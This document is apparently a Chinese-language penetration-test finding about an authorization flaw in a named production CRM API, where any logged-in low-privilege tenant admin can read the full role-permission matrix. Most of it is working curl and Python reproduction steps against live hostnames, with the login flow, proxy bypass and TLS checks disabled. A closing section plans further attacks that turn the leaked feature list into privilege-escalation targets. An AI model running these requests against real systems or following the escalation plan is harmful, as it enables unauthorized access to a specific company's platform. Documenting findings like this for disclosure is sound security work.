# KStore CRM prod /v1/user-roles + /v1/features —— 只验登录不验角色的 RBAC 矩阵泄露

## 一句话判据

用一枚**低权租户管理员**（`DP_ADMIN_WITH_SUB_DP`）的 Bearer 打到 `GET /v1/user-roles`，若
返回 200 且响应里出现**调用者自身角色以外**的高权角色（Super Admin / All Access DP …）并且它们的
`features` 位图里有大量 `true`，则「只校验登录、无角色过滤」成立。

## 前置条件

| 项 | 要求 |
|---|---|
| 身份 | 任意一枚**已登录**的低权租户管理员 Bearer（`DP_ADMIN_WITH_SUB_DP` 级即可），无需 SUPER_ADMIN |
| 租户头 | `storeId: kstore-global`（大小写敏感；`StoreId` / `storeID` 实测亦可） |
| 网络 | 必须**直连**：`curl --noproxy '*'` / python `http.client`(SSL 不校验) / `requests(trust_env=False)`。走本机 mitmproxy 会改写响应，是本类目标第一假阴性来源 |
| 无需 | Cookie、CSRF、二次验证、任何高权角色位 |

token 取法（同一平台上游认证面，可重复取得，TTL 3600s）：

```http
POST https://prod-platform-exlr8.exlr8now.com/v1/users/b2b/login
Content-Type: application/json

{"email":"<low-priv-tenant-admin>","password":"<REDACTED>"}
```

→ `HTTP 200`，JWT payload（base64url 解码）形如：

```json
{"cpId":"","dpId":"<tenant-uuid>","email":"<low-priv-tenant-admin>",
 "exp":<now+3600>,"role":"DP_ADMIN_WITH_SUB_DP","userID":"<tenant-uuid>"}
```

## 复现步骤

### 1) 三档对照（先做对照，否则容易把"需要登录"误判成"需要权限"）

```bash
H=https://prod-platform-kstore-crm.kstore.global
C=(-H 'storeId: kstore-global')
TK='<DP_ADMIN_WITH_SUB_DP 的 Bearer>'

# a) 无 Authorization
curl -sk --noproxy '*' "${C[@]}" "$H/v1/user-roles" -w '\n[%{http_code} %{size_download}]\n'
# -> 401 / 111B  {"error":"Authentication required","errCode":"UNAUTHORIZED","requestId":"..."}

# b) 垃圾 Bearer（证明是真验签，不是"有头就放行"）
curl -sk --noproxy '*' "${C[@]}" -H 'Authorization: Bearer aaa.bbb.ccc' \
     "$H/v1/user-roles" -w '\n[%{http_code} %{size_download}]\n'
# -> 401 / 111B，与 a) 逐字节同形

# c) 真 token
curl -sk --noproxy '*' "${C[@]}" -H "Authorization: Bearer $TK" \
     "$H/v1/user-roles" -o roles.json -w '\n[%{http_code} %{size_download}]\n'
# -> 200 / ~30308B
```

### 2) 主判据：统计每个角色的开启位

```bash
python3 - <<'EOF'
import json
d = json.load(open('roles.json'))
print("roles:", len(d))
for r in d:
    on = sum(1 for v in (r.get('features') or {}).values() if v)
    print(f"  {r.get('name'):28s} on={on:3d}  roleid={r.get('roleid')}")
EOF
```

实测（2026-11-10，prod）：

```
roles: 11
  Dp Admin                     ...
  PHYSICAL CP ADMIN            ...
  Integrated DP Operator       ...
  Super Admin                  on= 98
  Integrated DP                on= 60
  Mobile Recharge Dp           ...
  All Access DP                on= 52
  Sub Dp Admin                 ...
  DP Admin With Sub Dp         ...
  Info Access                  on=182
  Audit                        ...
```

调用者自己的角色只有 `DP_ADMIN_WITH_SUB_DP`，却能读到 `Super Admin` 的 98 个 `true` 位与
`Info Access` 的 182 个 `true` 位 —— **没有任何按角色的过滤**。

`Super Admin` 的开启位样例（原值，截前 12 个，按响应顺序）：

```
BTWOCORDERS / BTWOCORDERS_VIEW / BULK_UPLOADS / BULK_UPLOADS_CPPRODUCTVARIANT /
BULK_UPLOADS_CPUPLOAD / BULK_UPLOADS_DPPRODUCTVARIANT / BULK_UPLOADS_DPUPLOAD /
BULK_UPLOADS_IMAGEUPLOAD / BULK_UPLOADS_JOBS / BULK_UPLOADS_JOBS_ENQUEUE /
BULK_UPLOADS_JOBS_JOBS_ENQUEUE / BULK_UPLOADS_JOBS_VIEW ...
```

### 3) 第二个端点：生产环境完整功能位枚举表

```bash
curl -sk --noproxy '*' "${C[@]}" -H "Authorization: Bearer $TK" \
     "$H/v1/features" -o features.json -w '\n[%{http_code} %{size_download}]\n'
# -> 200 / ~13446B
python3 -c "import json;print(len(json.load(open('features.json'))))"
# -> 207    （dict，键即全部功能位，如 BTWOCORDERS / BULK_UPLOADS_* / CONTENTS / CONTENT_PARTNERS ...）
```

### 4) 稳定性与排除随机/缓存

同一请求连发 3 次（每次可重登换新 token），响应体 sha256 完全一致：
`/v1/user-roles` 三次同 hash、`/v1/features` 三次同 hash —— 内容稳定，不是随机噪声、不是按请求变化。

### 5) 相邻读面对照（关键：证明不是 /v1 全线放开）

同一 token / 同一套头：

| 请求 | 结果 |
|---|---|
| `GET /v1/orders/b2c/users/{任意 userID}` | 403 / 103B |
| `GET /v1/users/b2c/{任意 userID}/cashback-summary` | 403 / 103B |
| `GET /v1/cohorts` | 405 或 403 |
| `GET /v1/users/b2b` | 401（被包成 500 / 123B） |
| `GET /v1/jobs` | 200 / 61B `{"jobs":null}` |
| `GET /v1/system/pincodes` | 200 / 3609B（真实邮编集） |

⇒ `user-roles` / `features` 是**独立的授权豁免读面**，不是整个 `/v1` 放开了。

## 影响边界（不超卖）

- **已证实**：生产环境完整 RBAC 授权模型可被任意已登录的低权租户管理员导出 ——
  角色 id、角色名、207 个功能位枚举、每个角色的开启位集合。
- **未证实**：响应内**不含** `clientSecret` / `clientID` / `apiKey` / `secret` / `token`
  等凭据字段（全文关键词检索全 False）；不存在角色写端点，因此**不能**据此直接提权；
  也不是客户数据泄露。
- 定级 **medium** 的理由：泄露的是「权限提升的精确目标清单 + 生产环境授权模型」，
  属于提权前置侦察面，本身是读、是模型，不是数据主体。
- 同一报告另记录 stage 环境同路径同缺陷成立（16 个角色 / 26669B），
  与本条互为环境镜像；本条证据以 prod 为准。

## 失败 / 判否的常见原因

1. **走代理**：本机 mitmproxy 会改写或超时 → 先 `curl --noproxy '*'` 复跑一次（第一假阴性来源）。
2. **漏 `storeId: kstore-global` 头** → 出现非预期状态码。
3. **token 过期**：TTL 3600s，长跑脚本要每轮重登。
4. **把 401 理解成"需要管理员"**：401 只说明"需要登录"；本条的输入恰恰是低权 token，别去要高权账号。
5. **只测 `features` 不测 `user-roles`**：`features` 是功能位字典（无角色），单看它不足以证明"无角色过滤"，
   必须用 `user-roles` 里高权角色的 true 位来定案。

## 证伪条件（出现任一条即推翻本条）

1. 同路径换成 `DP_ADMIN_WITH_SUB_DP` 返回 403，或只返回调用者自身角色 → 不成立。
2. 30308B 响应里的角色集合只是调用者"能看到的"子集（即 Super Admin 位图为空 / 全 false）→ "无角色过滤"推翻。
   实测 Super Admin 有 98 个 true 位，此条件未触发。
3. 零凭据也能 200 → "必须已登录"前提推翻。实测：无头 401/111B、垃圾 token 401/111B，未触发。

## 拿它怎么用（后续动作）

- 用 `features` 的 207 个键去反查受保护端点：把位名转成路由/参数（如 `BULK_UPLOADS_*` → 批量上传面，
  `BTWOCORDERS*` → 后台订单面），再逐条测「低权 token 是否也能直接命中这些位对应的接口」——
  这才是从"矩阵泄露"升级为"实际越权"的正确路径，而不是在 `user-roles` 上继续打。
- 与同族条目联动：本目标的零凭据读面（storeId 商品目录 / landing-pages / creative-foundry）
  与全局 Bearer 守卫（cart/orders 全 401）已分别沉淀，本条补的是"授权模型本身"。

## 原始产物位置

`/root/artex/data/tasks/189/i68123/`：`lib.py`、`p1_prod_b2c.py`、`p4_roles.py`、`p18_final.py`、
`prod_user_roles.json`、`prod_features.json`。可按本节请求逐字复现。